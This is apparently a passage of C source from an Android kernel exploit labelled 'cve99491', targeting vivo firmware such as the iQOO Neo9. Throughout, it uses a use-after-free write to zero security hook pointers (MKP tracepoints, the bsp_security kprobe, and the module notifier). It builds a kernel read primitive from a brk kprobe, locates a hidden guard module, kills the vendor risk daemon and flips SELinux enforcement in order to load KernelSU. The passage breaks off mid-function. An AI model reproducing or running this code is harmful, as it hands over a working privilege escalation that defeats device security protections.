    "__tracepoint_android_vh_revert_creds",
    "__tracepoint_android_vh_exit_creds",
    "__tracepoint_android_vh_selinux_avc_insert",
    "__tracepoint_android_vh_selinux_avc_lookup",
    "__tracepoint_android_vh_selinux_avc_node_delete",
    "__tracepoint_android_vh_selinux_avc_node_replace",
    "__tracepoint_android_vh_selinux_is_initialized",
    "__tracepoint_android_vh_set_module_permit_before_init",
    "__tracepoint_android_vh_set_module_permit_after_init",
    "__tracepoint_android_vh_check_bpf_syscall",
    "__tracepoint_android_vh_check_file_open",
    "__tracepoint_android_vh_check_mmap_file",
};

/* mkp_demo_init() reads the presence-only /chosen/mkp_panic_on property.
 * If it exists, panic_on is set to 1 and a violation panics immediately
 * (policy 0/1/2) or after four hits (3..6).  If it is absent, panic_on stays
 * 0 and every violation only prints a warning.  The property name is the
 * only signal available before the first cred/SELinux operation; the TEE
 * cannot change the .ro_after_init byte after module init. */
static int mkp_panic_property_present(void) {
    static const char *const paths[] = {
        "/proc/device-tree/chosen/mkp_panic_on",
        "/sys/firmware/devicetree/base/chosen/mkp_panic_on",
    };
    int uncertain = 0;

    for (size_t i = 0; i < sizeof paths / sizeof paths[0]; i++) {
        if (access(paths[i], F_OK) == 0)
            return 1;
        if (errno != ENOENT)
            uncertain = 1;
    }
    return uncertain;
}

/* vr is disarmed before the cred patch.  Optional override: set
 * CVE99491_SKIP_VR=1 or create /data/local/tmp/cve99491.skipvr to run the
 * cred stage without the disarm. */
static int vr_skip_diag(void) {
    if (getenv("CVE99491_SKIP_VR") != NULL)
        return 1;
    if (access("/data/local/tmp/cve99491.skipvr", F_OK) == 0)
        return 1;
    return 0;
}

static int mkp_disarm_enabled(void) {
    const char *env = getenv("CVE99491_MKP_DISARM");

    if (env && *env)
        return env[0] != '0';
    if (strncmp(cfg.release, "5.10.", 5))
        return 0;
    return mkp_panic_property_present();
}

static int mkp_disarm(unsigned long long slide, long spray_n, long spread_ms) {
    const char *const *names = mkp_hook_names;
    size_t nnames = sizeof mkp_hook_names / sizeof mkp_hook_names[0];
    unsigned long long off = cfg.vr_funcs_off ? cfg.vr_funcs_off : 0x40ULL;
    int present = 0, cleared = 0, failed = 0;

    if (!mkp_disarm_enabled()) {
        printf("[*] mkp: disarm disabled\n");
        return 0;
    }
    for (size_t i = 0; i < nnames; i++) {
        unsigned long long tp = 0;

        if (!cve_patch_sym_lookup(names[i], &tp) || !tp)
            continue;
        present++;
        printf("[*] mkp: clear %s funcs @ %#llx\n", names[i],
               tp + slide + off);
        (void)fsync(1);
        {
            int ok = 0;

            if (direct_uaf_write_syn(tp + slide + off, spray_n,
                                     spread_ms) >= 0)
                ok = 1;
            if (!ok) {
                failed++;
                printf("[-] mkp: %s not cleared\n", names[i]);
                continue;
            }
            printf("[+] mkp: %s cleared\n", names[i]);
            (void)fsync(1);
        }
        spray_drain();
        cleared++;
    }
    printf("[mkp] hooks cleared=%d present=%d failed=%d\n", cleared, present,
           failed);
    (void)fsync(1);
    if (present && !cleared) {
        printf("[-] mkp: no hook could be cleared\n");
        return -1;
    }
    return 0;
}

/* --- optional vendor module-load gate (IQOO Neo9 PD2338) --------------
 * Some vivo firmware installs a bsp_security kprobe on load_module and a
 * MODULE_STATE_COMING notifier that veto kernelsu.ko.  Both are plain
 * pointers in writable data, so the same fixed-zero UAF store used for
 * kptr_restrict can neutralise them before the load:
 *   - walk kprobe_table[hash_64(load_module, 6)] (and load_module+8) and
 *     zero each node's pre_handler at +0x40;
 *   - zero the notifier slot at module_notify_list+0x40.
 * Walking the table needs a kernel read.  The read is a kprobe on
 * __do_sys_brk with a +0(%x0):u64 fetch that dereferences the address passed
 * in x0; the payload gates it with syscall(brk, addr) and reads the value
 * back from tracefs.  brk is used instead of init_module/capable because the
 * vendor gate can reject the module syscall before capable() runs, which
 * leaves a `capable` probe armed but never firing.  Profiles without the
 * three addresses skip the stage. */
#define GATE_EV            "cverdr"
#define GATE_PRE_HANDLER   0x40ULL
#define GATE_HASH_GOLDEN   0x61C8864680B583EBULL

static unsigned long long gate_hash64(unsigned long long val, unsigned bits) {
    if (bits < 1 || bits > 63)
        bits = 6;
    return (val * GATE_HASH_GOLDEN) >> (64 - bits);
}

/* Print the failing stage for the next few reads only; the hd-base scan
 * expects many failed reads and must stay quiet. */
static int g_gate_kread_dbg;

static void gate_kread_report(unsigned long long addr, const char *why,
                              long n, long err) {
    char on[16], en[16];
    int tracing_on = -1, enable = -1;

    if (g_gate_kread_dbg <= 0)
        return;
    g_gate_kread_dbg--;
    if (trace_rd(TR_PATH "/tracing_on", on, sizeof on) > 0)
        tracing_on = atoi(on);
    if (trace_rd(TR_PATH "/events/kprobes/" GATE_EV "/enable", en, sizeof en) > 0)
        enable = atoi(en);
    printf("[-] gate: kread %#llx fail=%s n=%ld errno=%ld tracing_on=%d enable=%d\n",
           addr, why, n, err, tracing_on, enable);
}

static int gate_probe_install(void) {
    (void)trace_wr(TR_PATH "/tracing_on", "1");
    (void)trace_wr(TR_PATH "/kprobe_events", "-:" GATE_EV "\n");
    if (trace_wr(TR_PATH "/kprobe_events",
                 "p:" GATE_EV " __do_sys_brk a=%x0 v0=+0(%x0):u64 v1=+8(%x0):u64\n") != 0) {
        if (g_gate_kread_dbg > 0)
            printf("[-] gate: kprobe_events write failed errno=%d\n", errno);
        return -1;
    }
    if (trace_wr(TR_PATH "/events/kprobes/" GATE_EV "/enable", "1") != 0) {
        if (g_gate_kread_dbg > 0)
            printf("[-] gate: kprobe enable failed errno=%d\n", errno);
        (void)trace_wr(TR_PATH "/kprobe_events", "-:" GATE_EV "\n");
        return -1;
    }
    return 0;
}

static void gate_probe_remove(void) {
    (void)trace_wr(TR_PATH "/events/kprobes/" GATE_EV "/enable", "0");
    (void)trace_wr(TR_PATH "/kprobe_events", "-:" GATE_EV "\n");
    (void)trace_wr(TR_PATH "/tracing_on", "0");
}

static unsigned long long gate_parse_num(const char *tok) {
    int base = 10;

    if (tok[0] == '0' && (tok[1] == 'x' || tok[1] == 'X'))
        base = 16;
    else {
        for (const char *q = tok; *q; q++) {
            if ((*q >= 'a' && *q <= 'f') || (*q >= 'A' && *q <= 'F')) {
                base = 16;
                break;
            }
        }
    }
    return strtoull(tok, NULL, base);
}

/* Find a whitespace-delimited `name` field in [line, end). */
static int gate_field(const char *line, const char *end, const char *name,
                      size_t nlen, unsigned long long *out) {
    const char *p = line;

    while (p + nlen <= end) {
        p = strstr(p, name);
        if (!p || p + nlen > end)
            return 0;
        if ((p == line || p[-1] == ' ' || p[-1] == '\t') &&
            p + nlen < end &&
            (p[nlen] == ' ' || p[nlen] == '\t' ||
             p[nlen] == '\r' || p[nlen] == '\n')) {
            const char *s = p + nlen, *e = s;
            char tok[32];
            size_t len;

            while (e < end && *e != ' ' && *e != '\t' && *e != '\r' &&
                   *e != '\n')
                e++;
            len = (size_t)(e - s);
            if (len >= sizeof tok)
                len = sizeof tok - 1;
            memcpy(tok, s, len);
            tok[len] = 0;
            *out = gate_parse_num(tok);
            return 1;
        }
        p += nlen;
    }
    return 0;
}

static int g_gate_reads;

/* Read one u64 at `addr`, optionally also `addr+8`, from a single brk
 * kprobe record.  The event carries a= (the brk argument) and v0/v1;
 * matching the record by a= removes the per-read filter rewrite, which
 * cost ~450 ms per read on this kernel.  Missing records are retried a
 * few times because trace visibility can lag slightly. */
static int gate_kread_fields(unsigned long long addr, unsigned long long *out0,
                             unsigned long long *out1) {
    static char buf[262144];
    int last_n = 0, last_e = 0;

    for (int attempt = 0; attempt < 3; attempt++) {
        int fd, e;
        ssize_t n;
        const char *p;

        fd = open(TR_PATH "/trace", O_WRONLY | O_TRUNC);
        if (fd >= 0)
            close(fd);
        (void)syscall(__NR_brk, (void *)addr);
        usleep(8000);
        fd = open(TR_PATH "/trace", O_RDONLY);
        if (fd < 0) {
            e = errno;
            gate_kread_report(addr, "trace_open", 0, e);
            return -1;
        }
        n = read(fd, buf, sizeof buf - 1);
        e = n < 0 ? errno : 0;
        close(fd);
        if (n <= 0) {
            last_n = (int)n;
            last_e = e;
            continue;
        }
        buf[n] = 0;
        for (p = buf; *p;) {
            const char *nl = strchr(p, '\n');
            const char *end = nl ? nl : p + strlen(p);
            const char *ev = strstr(p, GATE_EV ":");

            if (ev && ev < end) {
                unsigned long long a = 0, v0 = 0, v1 = 0;

                if (gate_field(p, end, "a=", 2, &a) && a == addr &&
                    gate_field(p, end, "v0=", 3, &v0)) {
                    if (out1) {
                        if (!gate_field(p, end, "v1=", 3, &v1))
                            v1 = 0;
                        *out1 = v1;
                    }
                    *out0 = v0;
                    g_gate_reads++;
                    return 0;
                }
            }
            if (!nl)
                break;
            p = nl + 1;
        }
        last_n = (int)n;
        last_e = 0;
    }
    if (g_gate_kread_dbg > 0) {
        gate_kread_report(addr, "no_record", last_n, last_e);
        if (last_n > 0) {
            char *nl = strchr(buf, '\n');
            int len = nl ? (int)(nl - buf) : 120;

            if (len > 160)
                len = 160;
            printf("[gate]   trace head: %.*s\n", len, buf);
        }
    }
    return -1;
}

/* Read one u64 at `addr`.  Returns 0 when the trace event was produced;
 * a faulting kernel read prints as 0. */
static int gate_kread(unsigned long long addr, unsigned long long *out) {
    unsigned long long v = 0;

    if (gate_kread_fields(addr, &v, NULL) != 0)
        return -1;
    *out = v;
    return 0;
}

/* Read addr and addr+8 from one record (notifier call/next walk). */
static int gate_kread_pair(unsigned long long addr, unsigned long long *v0,
                           unsigned long long *v1) {
    return gate_kread_fields(addr, v0, v1);
}

/* One u64 read for callers outside this file (the hdpatch precheck).  The
 * gate probe is installed for the duration of the read and removed again;
 * it only works inside the permissive window, which is where the hdpatch
 * stage runs. */
int cve_kread_u64(unsigned long long addr, unsigned long long *out) {
    int rc;

    if (gate_probe_install() != 0)
        return -1;
    rc = gate_kread(addr, out);
    gate_probe_remove();
    return rc;
}

/* Anchors that live inside the guard module's mapping: kprobe nodes and
 * notifier callbacks.  Collected before the notifier chain is cleared so the
 * hd base scan can walk down to the module's first page. */
#define GATE_ANCHOR_MAX 12
static unsigned long long g_gate_anchor[GATE_ANCHOR_MAX];
static int g_gate_anchor_n;

static void gate_anchor_add(unsigned long long a) {
    int i;

    if (!a)
        return;
    for (i = 0; i < g_gate_anchor_n; i++) {
        if (g_gate_anchor[i] == a)
            return;
    }
    if (g_gate_anchor_n < GATE_ANCHOR_MAX)
        g_gate_anchor[g_gate_anchor_n++] = a;
}

static int gate_probe_errno(void);

/* Zero `target` with the SYN store and read it back through the kprobe.
 * When the authoritative init_module probe already reports ENOEXEC the store
 * took effect, so the kprobe read-back (which costs trace buffer traffic) is
 * skipped. */
static int gate_zero(unsigned long long target, long spray_n, long spread_ms) {
    for (int t = 0; t < 3; t++) {
        unsigned long long v = 1;

        (void)direct_uaf_write_syn(target, spray_n, spread_ms);
        spray_drain();
        if (gate_probe_errno() == 8)
            return 0;
        if (gate_kread(target, &v) == 0 && v == 0)
            return 0;
    }
    return -1;
}

/* ENOEXEC (8) means the load reached module parsing, i.e. the kprobe gate
 * is open; anything else (EPERM) means the vendor probe still vetoes it.
 * A zero-filled junk image is used because a zero-length/NULL image can be
 * rejected before load_module on some kernels. */
static int gate_probe_errno(void) {
    static unsigned char junk[256];

    errno = 0;
    if (syscall(__NR_init_module, junk, sizeof junk, "") < 0)
        return errno;
    return 0;
}

/* Exposed to the shared load path: same probe the gate stage uses, so the
 * caller can refuse to finit_module() anything while the veto is armed. */
int cve_gate_probe(void) {
    return gate_probe_errno();
}

/* True when the profile carries the gate trio; firmware without the vendor
 * guard loads modules without a veto, so the probe has nothing to judge. */
int cve_cfg_gate_present(void) {
    return cfg.kprobe_table && cfg.load_module && cfg.module_notify_list;
}

/* On a failed gate, list what could still veto the load. */
static void gate_fail_detail(void) {
    char line[256];
    FILE *f = fopen("/proc/sys/kernel/modules_disabled", "r");

    if (f) {
        if (fgets(line, sizeof line, f))
            printf("[gate] modules_disabled=%s", line);
        fclose(f);
    }
    f = fopen("/proc/modules", "r");
    if (f) {
        int n = 0;

        printf("[gate] modules:");
        while (n < 64 && fgets(line, sizeof line, f)) {
            char *sp = strchr(line, ' ');

            if (sp)
                *sp = 0;
            printf(" %s", line);
            n++;
        }
        printf("\n");
        fclose(f);
    }
}

static int gate_clear(unsigned long long slide, long spray_n, long spread_ms) {
    unsigned long long kt, lm, notif;
    unsigned bits;
    int installed = 0, gate_err, i, hits = 0, opened = 0;
    long gt0 = now_ms();

    if (!cfg.kprobe_table || !cfg.load_module || !cfg.module_notify_list) {
        printf("[*] gate: stage disabled (no gate addresses in profile)\n");
        return 0;
    }
    g_gate_reads = 0;
    kt = cfg.kprobe_table + slide;
    lm = cfg.load_module + slide;
    notif = cfg.module_notify_list + slide +
            (cfg.notify_zero_off ? cfg.notify_zero_off : 0x40ULL);
    bits = (unsigned)(cfg.kprobe_hash_bits ? cfg.kprobe_hash_bits : 6);

    gate_err = gate_probe_errno();
    printf("[gate] kprobe gate probe: init_module errno=%d (8 = open)\n",
           gate_err);
    if (gate_probe_install() == 0)
        installed = 1;
    else
        printf("[!] gate: kprobe read unavailable\n");

    if (gate_err != 8) {
        if (!installed) {
            printf("[-] gate: kprobe gate closed and no read primitive\n");
        } else {
            /* Diagnose only the first few reads; the notifier walk and the
             * hd-base scan are expected to fail often and must stay quiet. */
            g_gate_kread_dbg = 8;
            /* Only hash(load_module) holds the load veto; load_module+8 is a
             * speculative second bucket and is walked only if the first one
             * did not open the gate.  Every fixed-zero store is an
             * independent UAF whose miss can write through a foreign object,
             * so stop as soon as init_module reports ENOEXEC. */
            for (i = 0; i < 2 && !opened; i++) {
                unsigned long long watch = lm + (unsigned long long)i * 8;
                unsigned b = (unsigned)gate_hash64(watch, bits);
                unsigned long long node = 0;
                int rc = gate_kread(kt + (unsigned long long)b * 8, &node);
                int depth = 0;

                printf("[gate] bucket %u -> %#llx (rc=%d)\n", b, node, rc);
                while (rc == 0 && node && depth < 6) {
                    unsigned long long pre = node + GATE_PRE_HANDLER;

                    printf("[gate] kprobe=%#llx pre@%#llx\n", node, pre);
                    gate_anchor_add(node);
                    if (gate_zero(pre, spray_n < 1024 ? 1024 : spray_n,
                                  spread_ms) == 0) {
                        printf("[gate] pre_handler cleared\n");
                        hits++;
                        if (gate_probe_errno() == 8) {
                            printf("[gate] kprobe gate open after this node\n");
                            opened = 1;
                            break;
                        }
                    } else {
                        printf("[-] gate: pre_handler still set\n");
                    }
                    rc = gate_kread(node, &node);
                    depth++;
                }
            }
            g_gate_kread_dbg = 0;
            if (opened) {
                gate_err = 8;
                printf("[gate] kprobe gate after clear: errno=8\n");
            } else if (!hits) {
                printf("[-] gate: no kprobe node found for load_module\n");
            } else {
                gate_err = gate_probe_errno();
                printf("[gate] kprobe gate after clear: errno=%d\n", gate_err);
            }
        }
    } else {
        printf("[gate] kprobe gate already open\n");
    }

    /* The chain is about to be zeroed; remember each callback, which points
     * into the guard module's .text, as a scan anchor.  If the head reads
     * zero the guard registered no notifier here, so skip the store: every
     * fixed-zero write is an independent UAF and only the ones actually
     * needed should be paid. */
    if (gate_err == 8) {
        /* The kprobe gate is already open (either it was open before the
         * stage or the kprobe node cleared it).  The notifier veto is moot,
         * so skip the notifier walk and its 1-3 fixed-zero UAF writes. */
        printf("[gate] gate already open, skip notifier clear\n");
    } else {
        unsigned long long nb = 0;
        int notif_empty = 0;

        if (installed && gate_kread(notif, &nb) == 0) {
            if (!nb) {
                notif_empty = 1;
            } else {
                int depth;

                for (depth = 0; depth < 8 && nb; depth++) {
                    unsigned long long cb = 0, next = 0;

                    if (gate_kread_pair(nb, &cb, &next) != 0)
                        break;
                    gate_anchor_add(cb);
                    nb = next;
                }
            }
        }

        if (notif_empty) {
            printf("[+] gate: module notifier already empty @ %#llx\n",
                   notif);
        } else {
            for (i = 0; i < 3; i++) {
                unsigned long long v = 1;

                (void)direct_uaf_write_syn(notif,
                                           spray_n < 512 ? 512 : spray_n,
                                           spread_ms);
                spray_drain();
                if (gate_probe_errno() == 8 || !installed ||
                    (gate_kread(notif, &v) == 0 && v == 0)) {
                    printf("[+] gate: module notifier cleared @ %#llx\n",
                           notif);
                    break;
                }
                printf("[gate] notifier retry %d\n", i + 1);
            }
            if (i >= 3)
                printf("[-] gate: notifier still set @ %#llx\n", notif);
        }
    }
    if (installed)
        gate_probe_remove();
    /* Also covers the kprobe-miss path: the notifier may have been the only
     * veto, so re-check the gate once both layers had their chance. */
    gate_err = gate_probe_errno();
    printf("[gate] gate after notifier clear: errno=%d\n", gate_err);
    if (gate_err != 8)
        gate_fail_detail();
    printf("[t] gate clear %ld ms reads=%d\n", now_ms() - gt0, g_gate_reads);
    (void)fsync(1);
    return gate_err == 8 ? 0 : -1;
}

/* --- hooks_defend base scan ------------------------------------------- */

/* Scan detail: distinguish "kprobe read failed" from "read a value that does
 * not match", and cap the detail lines so a failed scan stays readable. */
static int g_hd_dbg_left;
static int g_hd_read_fail;
static int g_hd_mismatch;

/* Accept a candidate module base only when every restore-store fingerprint
 * matches (or is already patched).  Requiring all three sites makes a false
 * positive very unlikely. */
static int hd_sites_match(unsigned long long base) {
    struct cve_hd_site sites[3];
    int n = cve_cfg_hd_sites(sites, 3);
    int seen = 0;

    for (int i = 0; i < n; i++) {
        unsigned long long v = 0, want;

        if (!sites[i].off)
            continue;
        if (gate_kread(base + sites[i].off, &v) != 0) {
            g_hd_read_fail++;
            if (g_hd_dbg_left > 0) {
                g_hd_dbg_left--;
                printf("[hd] cand=%#llx site%d +%#llx kread failed\n",
                       base, i + 1, sites[i].off);
                (void)fflush(stdout);
            }
            return 0;
        }
        want = (sites[i].expect1 << 32) |
               (sites[i].expect0 & 0xffffffffULL);
        if ((sites[i].expect0 || sites[i].expect1) && v == want) {
            seen++;
            continue;
        }
        /* Already rewritten to "mov w0,#0; ret". */
        if ((unsigned)(v & 0xffffffffu) == 0xd2800000u &&
            (unsigned)(v >> 32) == 0xd65f03c0u) {
            seen++;
            continue;
        }
        g_hd_mismatch++;
        if (g_hd_dbg_left > 0) {
            g_hd_dbg_left--;
            printf("[hd] cand=%#llx site%d +%#llx v=%#llx want=%#llx\n",
                   base, i + 1, sites[i].off, v, want);
            (void)fflush(stdout);
        }
        return 0;
    }
    return seen > 0;
}

/* hooks_defend hides itself from /proc/modules, maps and kallsyms, but its
 * kprobe structs and notifier blocks still live in its module mapping.  Walk
 * down from those anchors and fingerprint the restore-store instructions to
 * recover the module base. */
unsigned long long cve_scan_hd_base(unsigned long long slide,
                                    unsigned long long coresize) {
    unsigned long long kt, lm, limit, base = 0;
    unsigned bits;
    int i, a, depth;

    if (!cfg.kprobe_table || !cfg.load_module || !cfg.hd_store_off)
        return 0;
    if (!coresize || coresize > 0x400000)
        coresize = 0x20000;
    limit = coresize + 0x2000;
    if (limit > 0x40000)
        limit = 0x40000;
    kt = cfg.kprobe_table + slide;
    lm = cfg.load_module + slide;
    bits = (unsigned)(cfg.kprobe_hash_bits ? cfg.kprobe_hash_bits : 6);

    if (gate_probe_install() != 0) {
        printf("[hd] base scan: no kprobe read primitive\n");
        return 0;
    }
    for (i = 0; i < 2; i++) {
        unsigned b = (unsigned)gate_hash64(lm + (unsigned long long)i * 8,
                                           bits);
        unsigned long long node = 0;

        if (gate_kread(kt + (unsigned long long)b * 8, &node) != 0)
            continue;
        for (depth = 0; node && depth < 6; depth++) {
            unsigned long long next = 0;

            gate_anchor_add(node);
            if (gate_kread(node, &next) != 0)
                break;
            node = next;
        }
    }
    if (g_gate_anchor_n > 6)
        g_gate_anchor_n = 6;
    printf("[hd] base scan: anchors=%d coresize=%#llx limit=%#llx\n",
           g_gate_anchor_n, coresize, limit);
    g_hd_dbg_left = 12;
    g_hd_read_fail = 0;
    g_hd_mismatch = 0;
    for (a = 0; a < g_gate_anchor_n; a++)
        printf("[hd] anchor%d=%#llx\n", a, g_gate_anchor[a]);
    (void)fflush(stdout);
    for (a = 0; a < g_gate_anchor_n && !base; a++) {
        unsigned long long top = g_gate_anchor[a] & ~0xfffULL;
        unsigned long long off;

        for (off = 0; off <= limit && top >= off; off += 0x1000) {
            unsigned long long cand = top - off;

            if (!hd_sites_match(cand))
                continue;
            base = cand;
            break;
        }
    }
    printf("[hd] scan done: read_fail=%d mismatch=%d base=%#llx\n",
           g_hd_read_fail, g_hd_mismatch, base);
    (void)fflush(stdout);
    gate_probe_remove();
    return base;
}

/* --- wait-mode child -------------------------------------------------- */

#define CHILD_HELLO 0x9941cce1U

/*
 * The parent leaves /data/local/tmp/ksu.cfg with "ksud <slide> <path>"
 * before releasing the child.  Everything after the credential patch
 * talks through files, so the log is redirected to cve99491.ksu.out.
 * The permissive window was opened by the parent's AVC grant; the loader
 * only has to cover finit_module and then restore Enforcing.
 */
static void enforce_on(void) {
    int f = open("/sys/fs/selinux/enforce", O_WRONLY);

    if (f >= 0) {
        (void)!write(f, "1", 1);
        close(f);
    }
}

/* Fork a restorer before any handoff.  Leaving the device permissive for
 * long trips a vendor watchdog and reboots the phone, so every exec path
 * (ksud, tools, shell) must have one armed. */
static void ksu_arm_enforce_watchdog(void) {
    pid_t w = fork();

    if (w != 0)
        return;
    /* The permissive window must stay open through ksu_post_load (chmod
     * /data/adb + ksud sepolicy apply).  The caller restores Enforcing via
     * enforce_on() right after ksu_post_load, so the watchdog only confirms
     * that and forces the restore itself on timeout if the caller hangs. */
    for (int i = 0; i < 3000; i++) {
        int f = open("/sys/fs/selinux/enforce", O_RDONLY);

        if (f >= 0) {
            char c = 0;
            int n = (int)read(f, &c, 1);

            close(f);
            if (n == 1 && c == '1')
                _exit(0);
        }
        usleep(5000);
    }
    enforce_on();
    _exit(0);
}

/* Kill every process whose comm contains `needle`; used to stop the vendor
 * risk daemon. */
static int proc_kill_name(const char *needle) {
    DIR *d = opendir("/proc");
    struct dirent *e;
    int killed = 0;

    if (!d)
        return 0;
    while ((e = readdir(d))) {
        char path[64], comm[64];
        long pid = strtol(e->d_name, NULL, 10);
        ssize_t n;
        int fd;

        if (pid <= 0)
            continue;
        snprintf(path, sizeof path, "/proc/%ld/comm", pid);
        fd = open(path, O_RDONLY);
        if (fd < 0)
            continue;
        n = read(fd, comm, sizeof comm - 1);
        close(fd);
        if (n <= 0)
            continue;
        comm[n] = 0;
        if (strstr(comm, needle) && kill((pid_t)pid, SIGKILL) == 0)
            killed++;
    }
    closedir(d);
    return killed;
}

/* Number of vendor guard modules still listed in /proc/modules. */
static int guard_modules_left(void) {
    char buf[8192];
    ssize_t n;
    int fd = open("/proc/modules", O_RDONLY);
    int left = 0;

    if (fd < 0)
        return -1;
    n = read(fd, buf, sizeof buf - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = 0;
    for (char *ln = strtok(buf, "\n"); ln; ln = strtok(NULL, "\n")) {
        if (strstr(ln, "hooks_defend") || strstr(ln, "riskdetect") ||
            strncmp(ln, "vr ", 3) == 0)
            left++;
    }
    return left;
}


/* Post-load finish: stop the risk daemon, make /data/adb reachable, reload
 * the policy the module just patched, drop the spray caches, then report
 * what guard residue is left. */
/* Pre-load finish: make /data/adb reachable while the permissive window is
 * still open.  The official ksud late-load restores Enforcing as soon as it
 * loads the module, and the AVC setenforce grant is gone after that, so the
 * DAC chmod + relabel must land here, before the load, to survive. */
static void ksu_pre_load(void) {
    int rc;

    errno = 0;
    rc = chmod("/data/adb", 0711);
    printf("[p] chmod_adb=%d errno=%d\n", rc, rc ? errno : 0);
    if (access("/system/bin/restorecon", X_OK) == 0) {
        rc = system("/system/bin/restorecon -R /data/adb 2>/dev/null");
        printf("[p] restorecon=%d\n", rc);
    }
}

/* Post-load finish: stop the risk daemon, drop the spray caches, then report
 * what guard residue is left.  The manager completes its own sepolicy setup
 * once /data/adb is reachable, so nothing policy-related runs here. */
static void ksu_post_load(void) {
    int left;

    printf("[a] stoprisk=%d\n", proc_kill_name("riskdetect"));
    {
        int fd = open("/proc/sys/vm/drop_caches", O_WRONLY);

        if (fd >= 0) {
            (void)write(fd, "3\n", 2);
            close(fd);
        }
    }
    left = guard_modules_left();
    printf("[f] guard_left=%d\n", left);
    {
        int ef = open("/sys/fs/selinux/enforce", O_RDONLY);
        char eb[8] = {0};

        if (ef >= 0) {
            (void)!read(ef, eb, sizeof eb - 1);
            close(ef);
        }
        printf("[a] enforce_now=%s\n", eb[0] ? eb : "?");
    }
}


static void ksu_child_stage(void) {
    char cb[256], mode[16] = "", arg[160] = "";
    unsigned long long slide = 0;
    long spray_n = 512, spread_ms = 20;
    int cf = open("/data/local/tmp/ksu.cfg", O_RDONLY);
    int n, rc;

    if (cf < 0)
        return;
    n = (int)read(cf, cb, sizeof(cb) - 1);
    close(cf);
    unlink("/data/local/tmp/ksu.cfg");
    if (n <= 0)
        return;
    cb[n] = 0;
    if (sscanf(cb, "%15s %llx %ld %ld %159s", mode, &slide,
               &spray_n, &spread_ms, arg) < 2)
        return;
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("KSU mode=%s slide=%#llx arg=%s fsuid=%u euid=%u uid=%u\n", mode,
           slide, arg, child_fsuid(), (unsigned)geteuid(),
           (unsigned)getuid());
    (void)fsync(1);
    /* vivo hooks_defend ("bsp_security"): khs_num=1 plus the digest of the
     * module we are about to load.  Do these two writes before touching the
     * load gate, independent of whether this profile carries gate symbols. */
    ksu_bsp_release(ksu_embedded_ko());
    /* Neo9: this process owns the patched fsuid-0 credit, so the vendor
     * load gate has to be removed here rather than by the parent.  The
     * child was pinned to one CPU for the cred leak; spread the spray over
     * every core again for the fixed-zero stores. */
    if (cfg.kprobe_table && cfg.load_module && cfg.module_notify_list) {
        cpu_set_t all;
        long ncpu = sysconf(_SC_NPROCESSORS_CONF);

        if (ncpu <= 0 || ncpu > CPU_SETSIZE)
            ncpu = 8;
        CPU_ZERO(&all);
        for (long i = 0; i < ncpu; i++)
            CPU_SET(i, &all);
        (void)sched_setaffinity(0, sizeof all, &all);
        if (spray_setup() != 0) {
            printf("[-] gate: spray setup failed\n");
            enforce_on();
            printf("KSU_DONE rc=-1\n");
            return;
        }
        if (gate_clear(slide, spray_n, spread_ms) != 0) {
            printf("[-] gate: vendor module gate still closed\n");
            spray_release();
            enforce_on();
            printf("KSU_DONE rc=-1\n");
            return;
        }
        spray_release();
    }
    /* The gate step can take seconds, long enough for a vendor service to
     * restore kptr_restrict.  On gated firmware the parent's store is the
     * one that reliably lands, so report that the gate is clear, park while
     * it repeats the clear, then continue once it releases us.  A parent
     * timeout falls back to the local re-zero. */
    if (cfg.kprobe_table && cfg.load_module && cfg.module_notify_list) {
        printf("CVE_KPTR_GATE_DONE\n");
        (void)fsync(1);
        if (cve_flag_wait("/data/local/tmp/kptr.ok", 20000) != 0)
            printf("[!] kptr: parent handshake timed out\n");
        /* Capture hooks_defend's text base before the guard restores kptr
         * and /proc/modules starts printing zeroes. */
        (void)ksu_capture_hd_base(slide);
        printf("[kptr-child] kptr_restrict=%d\n",
               read_sysctl_int("/proc/sys/kernel/kptr_restrict"));
    }
    ksu_pre_load();
    ksu_arm_enforce_watchdog();
    /* Manager-supplied module: execve replaces this process, so
     * KSU_DONE only prints when the handoff itself failed. */
    rc = ksu_ksud_late_load(slide, arg, 1);
    if (rc == 0)
        ksu_post_load();
    /* Direct mode (and a failed exec) returns here; the child still has
     * fsuid 0, so close the window immediately instead of leaving it to
     * the watchdog timeout. */
    enforce_on();
    printf("KSU_DONE rc=%d\n", rc);
}

/* Final stage of the oracle child: redirect the loader log, run the KSU
 * stage and exit.  The caller exits right after. */
static void child_final_stage(void) {
    int of = open("/data/local/tmp/cve99491.ksu.out",
                  O_CREAT | O_WRONLY | O_TRUNC, 0644);

    if (of >= 0) {
        dup2(of, 1);
        dup2(of, 2);
        if (of > 2)
            close(of);
    }
    setvbuf(stdout, NULL, _IONBF, 0);
    ksu_child_stage();
}

static int wait_child_main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    uint32_t hello = CHILD_HELLO;
    (void)!write(4, &hello, sizeof(hello));
    for (;;) {
        char c;
        ssize_t n = read(3, &c, 1);
        if (n <= 0) {
            usleep(10000);
            continue;
        }
        printf("[child] cmd=%c uid=%u euid=%u\n", c, (unsigned)getuid(),
               (unsigned)geteuid());
        (void)fsync(1);
        if (c == 'X') {
            /* Wait for the flag file the parent creates after the cred
             * patch.  init may open shell_data_file, so the polling keeps
             * working across the SID move. */
            for (int i = 0; i < 1200; i++) {
                int gf = open("/data/local/tmp/go.flag", O_RDONLY);
                if (gf >= 0) {
                    char gb;
                    (void)!read(gf, &gb, 1);
                    close(gf);
                    break;
                }
                usleep(100000);
            }
            child_final_stage();
            _exit(3);
        } else if (c == 'E') {
            /* Userspace side channel for the direct vals path: the
             * caller writes cred->sgid, so euid reports the hit. */
            uint32_t eu = (uint32_t)geteuid();
            (void)!write(4, &eu, sizeof(eu));
        } else if (c == 'A') {
            /* Full cap readback: effective, permitted, inheritable, bounding
             * and the ambient bits that matter for the ksud handoff.  The
             * bounding set has no capget field, so query the same bit list
             * through PR_CAPBSET_READ. */
            struct {
                uint32_t version;
                int pid;
            } h = { 0x20080522u, 0 };
            struct {
                uint32_t eff, prm, inh;
            } d[2];
            uint64_t out[5] = { 0, 0, 0, 0, 0 };
            static const int cap_bits[] = { 0, 2, 16, 18, 33, 34, 35 };

            memset(d, 0, sizeof(d));
            if (syscall(SYS_capget, &h, d) == 0) {
                out[0] = (uint64_t)d[0].eff | ((uint64_t)d[1].eff << 32);
                out[1] = (uint64_t)d[0].prm | ((uint64_t)d[1].prm << 32);
                out[2] = (uint64_t)d[0].inh | ((uint64_t)d[1].inh << 32);
            }
            for (unsigned i = 0; i < sizeof(cap_bits) / sizeof(cap_bits[0]); i++) {
                uint64_t bit = (uint64_t)1 << cap_bits[i];

